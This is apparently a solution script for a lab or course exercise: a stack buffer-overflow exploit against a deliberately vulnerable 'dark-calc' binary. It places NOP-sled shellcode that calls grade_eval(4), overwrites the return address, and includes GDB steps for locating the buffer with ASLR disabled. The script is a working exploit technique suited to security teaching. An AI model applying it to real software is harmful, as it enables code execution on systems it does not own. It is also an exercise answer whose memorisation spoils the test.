#!/usr/bin/env python3
"""Task: jump to machine code we wrote on the stack (stack execution).

Attack outline
--------------
* `dark-calc` is compiled with an *executable stack* and, for this task, is
  run with ASLR disabled (`setarch -R ./dark-calc`, or under GDB, which also
  disables randomization).  The stack layout is therefore deterministic.

* The shellcode below calls `grade_eval(4)`:

      bf 04 00 00 00    mov  edi, 4
      68 87 1a 40 00    push 0x401a87   # &grade_eval
      c3                ret             # rip = grade_eval

  `push <addr>; ret` is used instead of `jmp`/`call` so the shellcode stays
  position independent (a `call` would need a rel32 offset that depends on
  where the shellcode lands).

* We place the shellcode at the start of `expression` (`rbp-0x10`), overflow
  the 16-byte buffer + 8-byte saved rbp, and overwrite the return address
  (at `rbp+8`, offset 24) with the address of `expression` itself.

* A short NOP sled in front of the shellcode gives a little slack against
  minor differences between the GDB run used to find the address and the
  actual test run.

How to find BUFFER_ADDR on the target machine
---------------------------------------------
    gdb ./attack/dark-calc
    (gdb) b input
    (gdb) run < /dev/null
    (gdb) p/x $rbp-0x10          # address of `expression`

Run the exploit with ASLR off:

    python3 payload_dark.py | setarch $(uname -m) -R ./attack/dark-calc
"""

import sys

# Address of `expression` (rbp-0x10) in `input` with ASLR disabled.
# Recompute with GDB if the target environment differs.
BUFFER_ADDR = 0x721000800FD0

# mov edi, 4 ; push 0x401a87 ; ret
SHELLCODE = (
    b"\xbf\x04\x00\x00\x00"      # mov  edi, 4
    b"\x68\x87\x1a\x40\x00"      # push 0x401a87  (&grade_eval in dark-calc)
    b"\xc3"                      # ret
)

payload = (
    b"\x90" * (16 - len(SHELLCODE))  # NOP sled
    + SHELLCODE                      # fills `expression` (16 bytes)
    + b"B" * 8                       # overwritten saved rbp (unused)
    + BUFFER_ADDR.to_bytes(8, "little")  # return address -> our shellcode
)

sys.stdout.buffer.write(payload + b"\n")
